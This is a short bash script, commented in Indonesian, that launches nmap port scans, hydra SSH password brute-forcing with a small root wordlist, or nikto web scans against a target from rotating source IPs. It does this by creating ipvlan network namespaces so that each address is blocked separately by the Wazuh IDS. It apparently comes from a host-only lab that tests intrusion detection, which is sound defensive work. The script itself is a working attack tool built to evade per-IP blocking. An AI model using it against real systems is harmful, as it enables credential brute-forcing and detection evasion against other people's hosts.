#!/usr/bin/env bash
# atk-ns.sh <ip> <nmap|hydra|nikto> <victim> — serang ASLI dari source IP bergilir
# via ipvlan L2 namespace (MAC induk sama; tiap IP diblokir Wazuh secara independen).
# Dijalankan sebagai ROOT di Kali (via sudo). Interface host-only Kali = eth1.
set -uo pipefail
IP="${1:?ip}"; TYPE="${2:?type}"; VIC="${3:?victim}"
IFACE="eth1"
NS="atk_${IP//./_}"
LINK="ipv${RANDOM}"
cleanup(){ ip netns del "$NS" 2>/dev/null; }
trap cleanup EXIT
ip netns del "$NS" 2>/dev/null
ip netns add "$NS"
ip link add "$LINK" link "$IFACE" type ipvlan mode l2
ip link set "$LINK" netns "$NS"
ip netns exec "$NS" ip addr add "$IP/24" dev "$LINK"
ip netns exec "$NS" ip link set "$LINK" up
ip netns exec "$NS" ip link set lo up
E(){ ip netns exec "$NS" "$@"; }
case "$TYPE" in
  nmap)  E nmap -sS -T4 -p 1-1000 "$VIC" >/dev/null 2>&1 ;;
  hydra) printf 'admin\nroot\n123456\npassword\ntoor\nletmein\nqwerty\ntest\nkali\nubuntu\n' > /tmp/wl.txt
         E hydra -l root -P /tmp/wl.txt -t 4 "ssh://$VIC" >/dev/null 2>&1 ;;
  nikto) E nikto -h "http://$VIC" >/dev/null 2>&1 ;;
  *) echo "type: nmap|hydra|nikto" >&2; exit 2 ;;
esac
echo "atk-ns done: $IP $TYPE -> $VIC"
